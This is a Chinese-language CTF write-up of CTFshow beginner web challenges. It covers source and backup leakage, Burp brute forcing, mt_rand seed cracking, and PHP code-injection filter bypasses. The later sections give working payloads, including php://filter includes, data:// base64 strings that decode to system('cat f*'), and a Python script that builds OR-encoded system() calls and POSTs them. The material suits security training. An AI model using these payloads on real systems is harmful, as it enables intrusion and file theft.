---
title: "CTFshow-web入门"
date: 2026-12-15
draft: false
categories: ["web"]
---

## 信息搜集

### web1

右键打开网页源代码

### web2

右键打不开，使用快捷键`ctrl+ U`

### web3

F12打开开发者工具，定位到网络面板，展开所有的响应标头，向下滑找到flag

 在 Web 里，“抓包”就是把浏览器和服务器之间的 HTTP/HTTPS 请求拦下来、看清楚、必要时改一改的过程，用来分析网站有哪些接口、传了什么参数、Cookie 里有什么等。最基础的是用浏览器自带的 F12 开发者工具里的 Network 面板：刷新页面或执行操作，就能看到每个请求的 URL、方法（GET/POST）、参数、请求头和响应内容，这是做信息搜集、理解网站数据流的必备手段。更进一步会用到 Burp Suite、Fiddler、Charles、mitmproxy 等“抓包代理”工具，把浏览器流量导到它们身上，这样不仅能查看，还能拦截并修改请求（比如改参数、改 Content-Type、伪造前端发不出来的奇怪请求），在 CTF 和 Web 安全测试中，抓包几乎是所有漏洞利用的起点。 这道入门题目里面，利用开发者工具的网络面板，对页面进行刷新，查看https://0853d982-ccf9-40d3-bfc0-0c86f69a89b2.challenge.ctf.show/这条记录，明显看到其响应体里的flag信息ctfshow{...}， 通过这次题目训练，对抓包有了较为基础的理解

### web4

题目提示robos.txt可能泄露信息，尝试访问url/robots.txt,响应结果出现flagishere.txt文件，又尝试访问url/flagishere.txt，拿到flag

 robots.txt 是放在网站根目录下的一个纯文本文件，相当于一个用来告诉搜索引擎爬虫“哪些地方可以爬，哪些地方不要爬” 的说明书。这道入门题目中 ，提示了robots.txt的信息，进而可以在题目url中添加robots.txt的后缀，获取到/flagishere.txt的关键信息，继续访问/flagishere.txt的内容，获取到flag

### web5

根据题目提示：phps源码泄露有时候能帮上忙，在地址栏输入/index.phps，下载文件，打开后发现flag

 phps泄露一般指的是服务器把 ".phps" 结尾的 PHP 源码文件直接当“高亮源码”给你看了，导致代码泄露，在ctf中，主要包括两种方式第一种比较基础，为直接修改后缀，添加index.phps的后缀可以直接下载php源码，进而直接获取flag等直接信息；第二种稍为进阶，利用/ robots.txt / 备份目录。这道题目提示为phps源码泄露，直接利用第一种方式，添加后缀直接下载源码，获取到flag信息

### web6

在url后加www.zip，然后得到文本文档，这个题需要注意的是点开文本文档是拿不到flag，需要把文件名复制到url后面回车得到

dirsearch脚本的初步使用与解压源码 dirsearch:一个用字典暴力枚举 Web 目录 / 文件的 Python 脚本;www.zip:把整站源码打包备份成 [www.zip](http://www.zip/) 放在网站根目录，却没做好访问控制，结果你可以直接通过 URL 把它下回来。先扫描，后访问，得到对应的flag信息。

### web7

直接访问url/.git/index.php

版本控制与git仓库的初步理解 Git 是一个分布式的版本控制系统，广泛应用于代码管理。它允许开发者追踪项目文件的更改历史，并协作开发。 Git 泄露 、版本控制漏洞是常见的安全问题，在开发者没有适当配置 Git 的情况下，直接利用dirsearch进行扫描，得到对应的git文件与ok状态的访问地址；之后直接进行访问，得到对应的flag

### web8

直接访问url/.svn/

版本控制与svn仓库的初步理解 在 CTF Web 题中， SVN（Subversion）和版本控制系统经常作为 漏洞和信息泄露的来源 ，类似于 Git，但其工作方式和使用场景有所不同。通过对 SVN 版本控制系统的配置不当或目录泄露，攻击者可以访问到项目的源代码、历史记录、敏感信息甚至是 flag。 svn泄露 、版本控制漏洞是常见的安全问题，在开发人员和系统管理员忽略配置 svn的情况下，直接利用dirsearch进行扫描，得到对应的.svn文件与ok状态的访问地址；之后直接进行访问，得到对应的flag

### web9

直接访问url/index.php.swp

vim缓存信息泄露的初步理解 “vim 缓存信息泄露”，本质就是出题人 / 开发在服务器上用 vim 编辑源码 ，留下了各种 编辑器缓存 / 备份文件 （`.swp`、`~`、`.bak` 等），结果这些文件也被 Web 服务器当成普通文件对外开放了，导致 **源代码泄露** 。 根据提示信息，采取手动猜路径的方法，直接得到.swp文件，得到flag。

### web10

F12,cookie中包含flag，url解码

cookie的初步理解 在ctf中， cooki相当于“服务器放在你浏览器里的小纸条，你用它上交‘身份’，而我们要想法看懂、改掉甚至伪造这张纸条。 根据题目中对于cookie的提示，先采用最简单的抓包方式，直接利用f12开发者工具进行抓包，获取到对应的信息如下，从中可以明显看到cookie中包含flag信息

### web11

通过dns检查查询flag https://zijian.aliyun.com/ TXT 记录，一般指为某个主机名或域名设置的说明。

查找flag.ctfshow.com域名下的txt记录

由于动态更新，txt记录会变，最终flag flag{just_seesee}

### web12

查看robots.txt文件

```
User-agent: *
Disallow: /admin/
```

查看源代码找到密码，访问url/admin/输入用户名：admin 和密码

### web13

根据题目提示 技术文档 在页面下面发现 document 下载发现里面存在后台地址和用户名密码登录成功获 得flag

### web14

根据提示，打开网页源码，搜索editor，访问editor发现编辑器，在上传文件的图片空间里，/var/www/html下面发现flag url/nothinghere/fl0000g.txt，访问目录得到flag

### web15

根据提示在页面下方发现QQ号码，url/admin，忘记密码，通过QQ号码查找到地址在西安，输入然后重置密码，获得flag

### web16

url/tz.php 发现PHPINFO能点进去找到flag

根据题目对于php探针的提示，同时了解到php相关概念后，采用最基础的直接猜路径，在靶场url后添加 `/phpinfo.php`等探针类型依次尝试，最后添加/tz.php后访问成功，确定该web网页使用的是雅黑php探针;之后继续查看phpinfo，经过一番搜索后得到flag

### web17

下载了dirsearch，扫描url得到[20:13:23] 200 -  934B - /backup.sql  ，直接访问url/backup.sql，下载sql文件得到flag

#### dirsearch参数速查

| 参数         | 作用                       | 示例                        |
| ------------ | -------------------------- | --------------------------- |
| `-u`         | 指定目标 URL               | `-u https://target.example` |
| `-l`         | 从文件读取目标 URL         | `-l urls.txt`               |
| `-w`         | 指定字典                   | `-w paths.txt`              |
| `-e`         | 指定扩展名                 | `-e php,html,js`            |
| `-f`         | 为字典词条追加扩展名和 `/` | `-w paths.txt -e php -f`    |
| `-r`、`-R`   | 开启递归并限制深度         | `-r -R 2`                   |
| `-i`、`-x`   | 包含或排除状态码           | `-i 200,301,403`            |
| `-t`         | 设置并发数                 | `-t 10`                     |
| `--max-rate` | 限制每秒请求数             | `--max-rate 5`              |
| `--delay`    | 设置请求间隔，单位为秒     | `--delay 0.5`               |
| `-O`、`-o`   | 设置报告格式和文件路径     | `-O json -o result.json`    |
| `-h`、`-hh`  | 查看常用或完整帮助         | `python3 dirsearch.py -hh`  |

### web18

查看源代码，发现[js/Flappy_js.js](https://463f16d3-48d8-4451-938b-586ee7ce35d9.challenge.ctf.show/js/Flappy_js.js) ，在里面发现\u4f60\u8d62\u4e86\uff0c\u53bb\u5e7a\u5e7a\u96f6\u70b9\u76ae\u7231\u5403\u76ae\u770b\u770b直接丢给CyberChef，解出你赢了，去幺幺零点皮爱吃皮看看，url/110.php，得到flag

### web19

查看源代码，发现$u==='admin' && $p ==='a599ac85a73384ee3219fa684296eaa62667238d608efa81837030bd1ce1bf04，密文为AES加密，密钥为key = "0000000372619038";偏移量为iv = "ilove36dverymuch";模式为CBC填充为ZeroPadding编码为Hex，通过CyberChef解出密码，回到原页面输入用户名和密码得到flag

### web20

用dirsearch扫描，得到[19:27:25] 301 -  169B - /db -> http://f83cd3ef-7cf5-4e10-a200-c49856940f2d.challenge.ctf.show/db/，再dirsearch -u https://f83cd3ef-7cf5-4e10-a200-c49856940f2d.challenge.ctf.show/db/ -e sql,bak,txt,zip,db,sqlite -x 400,403,404，得到[19:29:20] 200 - 348KB - /db/db.mdb  ，直接url//db/db.mdb ，下载一个db.mdb文件，用mdbtools直接strings db.mdb | grep -i "flag"找到flag（mac打不开，win直接用记事本打开检索flag）

### 知识点汇总

#### 1. 基础源代码与客户端行为 (Web 1-3, 10, 18-19)

这部分考查对浏览器基本工具和前端逻辑的理解。

- **查看源码**：了解 HTML 结构、注释、隐藏表单项。
- **控制台约束绕过**：学会使用快捷键（`Cmd/Ctrl + Opt + U`）或 `view-source:` 协议绕过右键禁用。
- **开发者工具 (F12)**：
  - **Network 面板**：观察 HTTP 响应头（Headers）和响应体（Body），识别 Flag 或敏感接口。
  - **Application 面板**：查看 **Cookie**、LocalStorage 存储的敏感信息。
- **前端逻辑分析**：
  - **JS 逆向/分析**：查看 `.js` 文件中的硬编码逻辑（如 Web 18 的 Unicode 编码、Web 19 的 AES 加密参数）。
  - **编码转换**：识别 Unicode（`\uXXXX`）、Base64、Hex 等，并学会使用 **CyberChef** 进行解码。

------

#### 2. 敏感文件与配置泄露 (Web 4-9, 17, 20)

开发或运维在配置服务器时的疏忽，导致了后端信息的直接暴露。

- **爬虫规则泄露**：`/robots.txt` 本意是引导爬虫，却常泄露后台目录（如 `/admin/`）或备份文件名。
- **源码泄露类型**：
  - **PHPS**：`.phps` 是 PHP 源码的高亮显示文件。
  - **备份文件**：常见的 `.bak`、`.zip`、`.tar.gz`、`.sql`（Web 17 数据库备份）。
  - **编辑器缓存**：Vim 异常退出产生的 `.swp` 文件（如 `/index.php.swp`）。
  - **数据库文件**：`.mdb` (Access)、`.sqlite`、`.db` 等（Web 20）。
- **目录扫描工具**：
  - **Dirsearch / Gobuster**：使用字典暴力枚举隐藏目录，这是 Web 安全测试的“基操”。

------

#### 3. 版本控制系统泄露 (Web 7-8)

- **Git 泄露**：`.git/` 目录如果未删除，攻击者可以通过特定的工具（如 GitHack）还原整个项目的源代码和提交历史。
- **SVN 泄露**：`.svn/` 目录同样包含代码版本信息。

------

#### 4. 域名与服务侦察 (Web 11, 16)

- **DNS 记录查询**：
  - **TXT 记录**：常用于配置 SPF 或域名校验，但也常被 CTF 题目用来藏匿 Flag。
- **PHP 探针**：
  - 如 `tz.php`（雅黑探针）、`phpinfo.php`。它们会暴露服务器的绝对路径、PHP 版本、已安装插件等敏感环境信息，是提权和进一步渗透的重要依据。

------

#### 5. 后台管理与逻辑缺陷 (Web 12-15)

- **后台地址搜集**：通过 `robots.txt`、技术文档、甚至页面底部的版权信息或联系方式（如 QQ 号）。
- **弱口令/硬编码密码**：在 JS 代码或公开的说明文档中直接寻找默认密码。
- **密码找回漏洞**：通过社工手段（如 Web 15 的 QQ 归属地查询）获取密保问题的答案，重置后台管理员密码。
- **富文本编辑器漏洞**：
  - **Editor 路径**：如 UEditor、KindEditor。通过其内置的文件浏览器或图片上传管理功能（Web 14），可以直接遍历服务器目录。

## 爆破

### web21

前提条件：已知用户名是admin。打开代理和Burp Suite，随便输入密码123尝试登陆同时利用Burp Suite抓包。解码发现格式为admin:123，可以进行爆破。爆破原理：利用多个payload（进攻指令），对返回数据进行对比分析，得到唯一不同的就是可能的密码。将所抓包send to intruder，选择sniper模式。加载题目所给字典，设置前缀admin:（因为字典中只包含了密码），并对其进行base64编码（匹配Authorization请求头格式）。进行爆破，找到状态不同的即为正确答案。解码，登录，找到flag。

### web22

域名更新后，flag.ctf.show域名失效，内容是flag{ctf_show_web}

### web23

写脚本，但我不会，得到/?token=422

### web24

终端运行php -r 'mt_srand(372619038); echo mt_rand();'得到1155388967**%**  ，然后填入?r=1155388967得到flag

### web25

mt_scrand(seed)这个函数的意思，是通过分发seed种子，然后种子有了后，靠mt_rand()生成随机 数。 在之前自己还以为需要暴力破解cookie,最后师傅们给我介绍了一个脚本，专门用来跑mt_srand()种子和 mt_rand()随机数的 这里自己解释一下为什么每一次的mt_rand()+mt_rand()不是第一次的随机数相加？？ 因为生成的随机数可以说是一个线性变换（实际上非常复杂）的每一次的确定的但是每一次是不一样的，所以不能 进行第一次*2就得到mt_rand()+mt_rand() 使用说只要我们得到种子就可以在本地进行获得自己想要的值 解题：通过随机数来寻找种子 我们让 ?r=0 得到随机数。这里我得到的是 183607393 每一次不一样(因为flag值在变化) 然后下载 php_mt_seed4.0 我们在linux下面使用 gcc进行编译 gcc php_mt_seed.c -o php_mt_seed 之后运行脚本添加随机数 ./php_mt_seed 183607393

找到对应的版本这里自己的运气好第一个出来的自己验证了一下发现就是这个 注：可能存在多个种子需要自己进行判断 通过种子找到第一个随机数就是上面的随机数。

payload： ?r=183607393 Cookie: token=794171094

### web26

打开bp抓包点击安装后的请求包，发送至Repeater重发器模块，点击Send发送，查看响应包，即可获取flag

### web27

burpsuit爆破，学生学籍信息查询系统可以查询学号，录取名单有姓名和身份证号码（不全）所以爆破身份证号，得到身份证号：621022199002015237登录得到学号，然后登录得到flag

这题主要是身份证出生日期爆破，先拦截然后将出生日期设置为变量，attack type默认为狙击手模式，Payloads选项卡中payload type改为Dates模式，payload settings中为Dates设置起始和终止日期，注意Format项改为自定义的yyyyMMdd，然后开始爆破，爆破结束后length字段降序排序，相应包最长的应该就是响应成功的包

### web28

打开靶机，发现跳转到url/0/1/2.txt，发现上两级目录都是纯数字，猜测爆破一下目录试试，打开bp抓到请求包，发送到Intruder攻击模块将目录中的0和1设置为变量，Attack type设置为Cluster bomb模式，Payloads中两个Payload type都改为Numbers，给Numbers设置初始值0和终止值为100，开始爆破，爆破结束后，将Status code字段升序排序，找到一个状态码为200的响应包，查看响应包，可获取falg

### 知识点汇总

#### 1. HTTP 认证与 Base64 爆破 (Web 21)

- **Authorization 头**：Web 21 涉及的是 HTTP Basic 认证。浏览器会将用户名和密码以 `admin:password` 的格式拼接，再进行 Base64 编码。
- **Intruder 技巧**：
  - **Payload Processing**：在 Burp 中，不能直接爆破密码，需要使用 `Add prefix (admin:)`（添加前缀）和 `Base64-encode`（编码）处理插件，使 Payload 符合服务器要求的格式。

#### 2. PHP 伪随机数漏洞 (Web 23, 24, 25)

这是 CTF Web 题中的经典考点。**“伪”**随机意味着它是可以被预测的。

- **种子 (Seed) 与序列**：
  - `mt_srand($seed)`：设置随机数种子。
  - `mt_rand()`：根据种子生成随机数。
  - **核心原理**：只要种子确定，生成的随机数序列（第一个、第二个...第 n 个）就是完全固定的。
- **逆推种子 (php_mt_seed)**：
  - 如果你知道 `mt_rand()` 输出的一个或多个结果，就可以使用工具（如 `php_mt_seed`）通过穷举法逆向推算出原始的 `$seed`。
- **跨请求保持**：在 Web 25 中，种子一旦在当前会话中固定，后续的所有 `mt_rand()` 调用都遵循该种子的序列。

#### 3. 复杂爆破模式 (Web 27, 28)

Burp Suite 的 **Attack Type** 选择是解题效率的关键：

- **Sniper (狙击手)**：一个变量，或者多个变量轮流爆破（最常用）。
- **Cluster Bomb (集束炸弹)**：多个变量的**笛卡尔积**。例如 Web 28 中，目录 A 是 0-100，目录 B 是 0-100，总共会尝试 $100 \times 100 = 10,000$ 次请求。
- **Payload Types**：
  - **Dates (日期)**：专门用于爆破身份证号、生日等（Web 27）。可以自定义格式如 `yyyyMMdd`。
  - **Numbers (数字)**：用于爆破学号、ID、目录名。

#### 4. 逻辑绕过与安装包残留 (Web 26)

- **安装文件利用**：很多 CMS 在安装成功后不会自动删除 `install.php` 或相关逻辑。Web 26 提示我们，通过抓取安装过程中的请求并重发（Repeater），可能绕过前端限制直接获取系统初始化的敏感信息（如 Flag）。

| **维度**       | **掌握程度**                           | **关键工具/命令**                   |
| -------------- | -------------------------------------- | ----------------------------------- |
| **爆破技术**   | 熟练掌握多字段、特定格式、日期格式爆破 | Burp Suite (Intruder: Cluster Bomb) |
| **加密处理**   | 了解 HTTP Basic 认证流程               | Base64 编码/解码                    |
| **随机数安全** | 理解种子泄露导致随机数可预测           | `php_mt_seed`, `mt_srand`           |
| **信息分析**   | 能从录取名单等零散信息中提取爆破字典   | 观察力 + 构造字典能力               |

## 命令执行

### web29

这题过滤了flag，不能直接打flag

1.直接*代替其中的字符

`?c=system("cat fl*g.php");`

注：因为浏览器默认不显示php的标签所以需要右键查看源代码，或者直接用grep匹配出flag

2.`?c=system("cp fl*g.php a.txt ");`

再访问/a.txt

### web30

过滤了关键词 `flag`、`system` 和 `php`（不区分大小写）。

#### 第一步：查看目录文件

首先确定 flag 文件的确切名称。

```
?c=echo(`ls`);
```

#### 第二步：读取文件内容

假设目录下有 `flag.php`，使用通配符绕过：

```
?c=passthru("cat f*");
```

查看源代码

### web31

正则表达式 `/flag|system|php|cat|sort|shell|\.| |\’/i` 禁用了以下内容：

- **关键词**：`flag`, `system`, `php`, `cat`, `sort`, `shell`（且不区分大小写）。
- **特殊符号**：`.` (点), ` ` (空格), `'` (单引号)。

#### 绕过思路

##### 1. 绕过 `system` 限制

虽然 `system` 被禁用了，但 PHP 中还有其他执行系统命令的函数：

- `passthru()`
- `exec()`
- `shell_exec()`
- **反引号 (`` `)**：这是 `shell_exec()` 的快捷方式，非常适合绕过关键字过滤。

##### 2. 绕过空格限制

在 Linux 环境下，可以使用以下字符代替空格：

- `%09` (Tab 键的 URL 编码)
- `${IFS}` (Shell 的内部字段分隔符)
- `$IFS$9`

##### 3. 绕过 `flag` 和 `cat` 限制

- **文件名通配符**：用 `f*` 或 `f???` 代替 `flag`。
- **替代命令**：用 `tac` (倒序读取), `more`, `less`, `nl` (带行号读取) 代替 `cat`。

#### 构造 Payload

##### 利用反引号和 `tac`

利用 `echo` 配合反引号执行命令。

```
?c=echo%09`tac%09f*`;
```

- `%09` 绕过空格。
- `tac` 绕过 `cat`。
- `f*` 绕过 `flag`。

### web32

#### 绕过思路

由于 `(` 和 `;` 被过滤，我们无法直接调用函数（如 `system()`），也无法写出标准的多行语句。我们需要利用 PHP 的**语言构造器**和**短标签**特性。

##### A. 绕过分号 `;`

在 PHP 的 `eval()` 中，你可以使用 `?>`（PHP 结束标签）来代替分号。

##### B. 绕过括号 `(`

`include` 和 `require` 是 PHP 的**语言构造器**，不是函数，因此调用它们不需要括号。 例如：`include $_GET[1]?>`

##### C. 绕过空格

在 Linux 环境下，URL 中可以使用 `%09` (Tab 键) 或 `$IFS$9` 等方式绕过。但在 PHP 代码中，如果 `include` 后紧跟变量，有时连空格都不需要。

##### D. 绕过 `flag` 等关键字

最常用的技巧是**参数逃逸**：在 `c` 中执行一个不被过滤的语句，去调用另一个不受过滤限制的参数（如 `$_GET[1]`）。

#### Payload

##### 利用 `include` 和伪协议读取文件

```
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php
```

- **原理**：`c` 的内容是 `include$_GET[1]?>`，没有触碰任何黑名单。
- **执行**：它会包含参数 `1` 指向的内容。由于 `flag.php` 直接读取会被服务器解析而不显示源码，我们使用 `php://filter` 将其转为 Base64 编码，读出来后再自行解码。

### web33

#### 1. 核心过滤分析

过滤了以下内容：

- **关键词**：`flag`, `system`, `php`, `cat`, `sort`, `shell`, `echo`（堵死了直接读取和常用的系统调用）。
- **符号**：
  - `.` (点)：无法直接写文件名或后缀。
  - ` ` (空格)：无法分隔命令参数。
  - `'` 和 `"` (引号)：无法构造字符串。
  - `` `(反引号)：无法执行 Shell 命令。
  - `;` (分号)：无法结束语句（**关键限制**）。
  - `(` (括号)：无法直接调用函数，如 `system()` 或 `eval()`。

#### 2. 绕过思路：文件包含 (Include)

在 PHP 中，`include` 是一个**语言结构**而非函数，因此它**不需要括号**。利用这一点，我们可以尝试通过 `include` 包含一个受控的外部变量。

由于分号 `;` 被禁，我们可以利用 PHP 的**闭合标签 `?>`** 来代替分号结束当前的语句。

#### Payload 构造：

```
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php
```

**代码解析：**

- **`include$_GET[1]?>`**：
  - `include` 不需要括号。
  - `$_GET[1]` 避开了正则对变量 `$c` 的内容检查。
  - `?>` 是 PHP 的闭合标签，用于替代被禁用的分号 `;`。
- **`&1=...`**：
  - 在参数 `1` 中，我们可以自由使用被过滤的字符（如 `php`, `flag`, `.` 等）。
  - 使用 `php://filter` 协议将 `flag.php` 的内容进行 Base64 编码读出（防止被服务器直接解析而不显示）。

### web34

以下内容被禁止了：

- **关键词**：`flag`, `system`, `php`, `cat`, `sort`, `shell`, `echo`
- **特殊字符**：`.` (点), ` ` (空格), `'` (单引号), `` ` (反引号), `;` (分号), `(` (左括号), `:` (冒号), `"` (双引号)

#### Payload

同33

### Web35

#### 代码逻辑分析

代码通过 `$_GET['c']` 接收参数，并使用 `preg_match` 进行了严格的黑名单过滤。被过滤的关键字和字符包括：

- **关键字**：`flag`, `system`, `php`, `cat`, `sort`, `shell`, `echo`
- **特殊字符**：`.` (点), ` ` (空格), `'` (单引号), `` ` (反引号), `;` (分号), `(` (左括号), `:` (冒号), `"` (双引号), `<` (小于号), `=` (等于号)

#### Payload 

同33

### web36

比上一题多了**数字**：`0-9` 全被封死。

#### 最终 Payload 构造

我们可以利用 `include` 包含一个由另一个参数传入的伪协议流。

Payload 示例：

```
?c=include$_GET{a}?>&a=php://filter/read=convert.base64-encode/resource=flag.php
```

**逻辑解析：**

**`&a=...`**：

- 后端脚本只检查 `$_GET['c']`，不检查 `$_GET['a']`。
- 我们在 `a` 中构造完整的读取逻辑：利用 `php://filter` 将 `flag.php` 的内容转为 Base64 编码输出（直接包含 `.php` 文件会被执行而看不到源码，所以需要编码）。

### web37

尝试

```
?c=include$_GET[1]?>&1=php://filter/convert.base64-encode/resource=flag.php
```

但是没有回显

错误：`include($c)` 中 `$c` 是作为**文件路径**传入的，不是 PHP 代码。PHP 会尝试打开一个名为 `include\n$_GET[1]?>` 的文件，当然不存在。

#### 核心代码审计

- **`error_reporting(0);`**: 屏蔽所有报错信息。这意味着即使包含失败，页面也不会显示路径错误或权限错误，增加了盲测的难度。
- **`if(!preg_match("/flag/i", $c))`**:
  - 这是代码的关键防御机制。使用正则表达式检查变量 `$c`。
  - `/i` 修饰符表示**不区分大小写**。
  - **意图**：防止用户直接通过 `?c=flag.php` 读取 flag。
- **`include($c);`**: 漏洞触发点。PHP 会尝试将被包含文件作为 PHP 脚本执行。
- **`echo $flag;`**: 关键点。注意，这个 `echo` 在 `include` 之后。这意味着只要 `flag.php` 被成功包含，其中定义的 `$flag` 变量就会进入当前作用域，并被这行代码打印出来。

#### payload

```
?c=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgZionKTs/Pg==
```

#### `data:` 协议

`data:` 可以把内容直接放进 URI，常见格式是：

```text
data:<媒体类型>;base64,<编码后的内容>
```

例如，`data:text/plain;base64,SGVsbG8=` 表示文本 `Hello`。Base64 只是编码方式，不是加密。

##### 用 payload 理解它

```text
?c=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgZionKTs/Pg==
```

这行中的 `data://` 是 **PHP 的 data 流包装器**写法，与标准 `data:` URI 写法略有不同。它让后面的 Base64 内容可以作为数据被读取。解码后得到：

```php
<?php system('cat f*');?>
```

### web38

#### 代码逻辑分析

1. **目标**：注释提示 `flag in flag.php`，说明我们的目标是读取或包含 `flag.php`。
2. **输入控制**：通过 `$_GET['c']` 接收参数。
3. **正则过滤**：`preg_match("/flag|php|file/i", $c)`。
   - 这个正则表达式会检查变量 `$c` 中是否包含关键字 `flag`、`php` 或 `file`（不区分大小写）。
   - 如果匹配到这些词，代码就不会执行 `include($c)`。
4. **漏洞点**：`include($c)`。这是一个文件包含函数，如果能绕过过滤并成功包含 `flag.php`，由于代码最后有一句 `echo $flag;`，变量 `$flag`（通常定义在 `flag.php` 中）就会被打印出来。

做法和37差不多

```
?c=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgZmxhKicpOyA/Pg==
```

### web39

**`include($c.".php");`**：

它强制在你的输入后面加上 `.php` 后缀。这意味着如果你直接输入 `index`，它会包含 `index.php`。

- 如果你输入 `?c=data://text/plain,<?php phpinfo(); ?>`
- 最终包含的语句变成了：`include("data://text/plain,<?php phpinfo(); ?>.php")`

**关键原理：** PHP 在执行 `include` 包含的代码时，一旦遇到 **`?>` (PHP 闭合标签)**，就会认为 PHP 代码段已经结束。之后的任何内容（包括自动拼接的 `.php`）都会被当作 **普通字符串/HTML** 直接显示在页面上，而不会被当作 PHP 代码解析执行。

**payload**  

```
?c=data://text/plain,<?php system("tac fla*.php")?>
```

### web40

#### 第一步：确认环境与注入点

打开题目页面，看到源码。首先确认变量 `c` 是通过 GET 方式传入的。

- **注入点**：`URL/?c=`
- **目标**：读取服务器上的 `flag.php`。

#### 第二步：测试并寻找“当前目录”

在无法使用 `'.'` 的情况下，我们需要确认 PHP 能否找到当前目录。

1. 在浏览器输入： `?c=print_r(localeconv());`
2. **观察结果**：应该能看到一个数组输出。
3. **确认逻辑**：数组的第一个元素（`[decimal_point]`）通常是 `.`。 使用 `pos()` 提取它：`?c=print_r(pos(localeconv()));` 页面如果只显示一个 `.`，说明这步成功了。

#### 第三步：查看文件列表

我们需要确认 `flag.php` 到底在不在当前目录下，以及它排在第几个。

1. 输入 Payload： `?c=print_r(scandir(pos(localeconv())));`

2. **观察返回的数组**，假设结果如下：

   ```
   Array ( 
     [0] => . 
     [1] => .. 
     [2] => flag.php 
     [3] => index.php 
   )
   ```

   *注意：此时 `flag.php` 的索引是 **2**。*

#### 第四步：移动指针定位文件

这是最关键的一步。我们需要让 PHP 的“准星”对准 `flag.php`。

1. **尝试反转数组**： `?c=print_r(array_reverse(scandir(pos(localeconv()))));`
   - **结果**：`Array ( [0] => index.php [1] => flag.php [2] => .. [3] => . )`
   - **分析**：此时 `flag.php` 排在**第二个**位置。
2. **使用 `next()` 移动指针**： 在 PHP 中，数组刚产生时指针指向第一个（`index.php`）。调用 `next()` 后，指针会向后移动一位，指向 `flag.php`。

#### 第五步：读取文件源码（最终 Payload）

现在万事俱备，我们要把 `print_r` 换成能读取文件内容的函数（如 `show_source` 或 `highlight_file`）。

**操作步骤：**

1. 在浏览器地址栏输入最终 Payload：

   ```
   ?c=show_source(next(array_reverse(scandir(pos(localeconv())))));
   ```

2. **按下回车**。

3. **查看结果**：页面上会直接喷出 `flag.php` 的源代码（通常带有语法高亮）。

### web41

```php
if(isset($_POST['c'])){
    $c = $_POST['c'];
if(!preg_match('/[0-9]|[a-z]|\^|\+|\~|\$|\[|\]|\{|\}|\&|\-/i', $c)){
        eval("echo($c);");
    }
}else{
    highlight_file(__FILE__);
}
```

分析正则，它会匹配任意一个数字字符、小写字母、"^"、"+"、"~"、"$"、"["、"]"、"{"、"}"、"&" 或 "-"，并且在匹配时忽略大小写。可以说过滤了大部分绕过方式，但是还剩下"|"没有过滤。所以这道题的目的就是要我们使用ascii码为0-255中没有被过滤的字符进行或运算，从而得到被绕过的字符。

首先对ascii从0-255所有字符中筛选出未被过滤的字符，然后两两进行或运算，存储结果。
跟据题目要求，构造payload的原型，并将原型替换为或运算的结果
使用POST请求发送c,获取flag

```python
import re
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

url="https://0da55410-d13d-4e2d-a976-418ee4981bb2.challenge.ctf.show"  #根据不同修改

a=[]
ans1=""
ans2=""
for i in range(0,256):
    c=chr(i)
    tmp = re.match(r'[0-9]|[a-z]|\^|\+|\~|\$|\[|\]|\{|\}|\&|\-',c, re.I)
    if(tmp):
        continue
        #print(tmp.group(0))
    else:
        a.append(i)

# eval("echo($c);");
mya="system"  #函数名 这里修改！
myb="ls"      #参数 
def myfun(k,my):
    global ans1
    global ans2
    for i in range (0,len(a)):
        for j in range(i,len(a)):
            if(a[i]|a[j]==ord(my[k])):
                ans1+=chr(a[i])
                ans2+=chr(a[j])
                return;
for k in range(0,len(mya)):
    myfun(k,mya)
data1="(\""+ans1+"\"|\""+ans2+"\")"
ans1=""
ans2=""
for k in range(0,len(myb)):
    myfun(k,myb)
data2="(\""+ans1+"\"|\""+ans2+"\")"

data={"c":data1+data2}
r=requests.post(url=url,data=data,verify=False)
print(r.text)
```

运行结果

```python
flag.php
index.php
index.php
```

将里面的ls改成cat flag.php再运行即可得到flag

```python
# ==================== 代码注释 ====================
#
# 1. 作用
#    用允许使用的字符，通过 PHP 字符串按位或运算构造函数名和参数，
#    尝试绕过禁止直接输入字母、数字的过滤规则。
#    本例的目标调用是 system("ls")和system("cat flag.php")。
#
# 2. 可用字符集合 a
#    遍历 0～255 对应的字符，使用正则排除数字、英文字母和指定符号，
#    将剩余字符的编码存入列表 a。
#    re.I 表示忽略大小写，因此大小写英文字母都会被排除。
#    正则需要根据题目的服务端过滤规则修改。
#
# 3. 按位或原理
#    PHP 中，两个字符串执行 | 运算，会对对应字节进行按位或。
#    例如：
#        "@" 的编码为 0x40，二进制为 01000000
#        "/" 的编码为 0x2F，二进制为 00101111
#        两者按位或得到           01101111，即字符 "o"
#    因此，PHP 表达式 "@" | "/" 的结果是 "o"。
#
# 4. myfun(k, my)
#    my 表示目标字符串，k 表示当前需要构造的字符位置。
#    ord(my[k]) 获取目标字符的编码。
#    函数从 a 中寻找两个编码，使 a[i] | a[j] 等于目标编码。
#    找到后，将两个字符分别追加到 ans1 和 ans2。
#    由于 x | y 等于 y | x，j 从 i 开始，避免重复搜索。
#
# 5. 构造函数名和参数
#    mya 保存函数名 "system"，myb 保存参数 "ls/cat flag.php"。
#    第一次循环构造函数名，生成 data1。
#    清空 ans1、ans2 后，第二次循环构造参数，生成 data2。
#    data1 和 data2 的形式都是：("字符串1"|"字符串2")。
#
# 6. 拼接载荷
#    data1 + data2 是 Python 字符串拼接，结果形式为：
#        ("编码串1"|"编码串2")("编码串3"|"编码串4")
#    PHP 计算按位或表达式后，得到类似：
#        ("system")("ls/cat flag.php")
#    在支持这种表达式调用形式的 PHP 执行上下文中，可调用对应函数。
#
# 7. 发送请求
#    data 将载荷放入表单参数 c，通过 POST 提交给目标地址。
#    verify=False 关闭 HTTPS 证书校验。
#    disable_warnings() 隐藏关闭证书校验产生的警告。
#    print(r.text) 输出服务器返回的响应内容。
#
# 8. 注意事项
#    能否成功取决于服务端如何执行参数 c、过滤规则和 PHP 环境。
#    如果某个目标字符找不到对应组合，原代码不会报错，会生成缺字的载荷。
#    原代码也没有处理双引号、反斜杠等字符的 PHP 字符串转义。
#    载荷末尾是否需要分号，需要根据服务端的代码拼接方式判断。
```

### web42

```php
if(isset($_GET['c'])){
    $c=$_GET['c'];
    system($c." >/dev/null 2>&1");
}else{
    highlight_file(__FILE__);
}
```

将 get 请求传递的 c 的内容与后面内容进行拼接后作为 system  函数的参数；

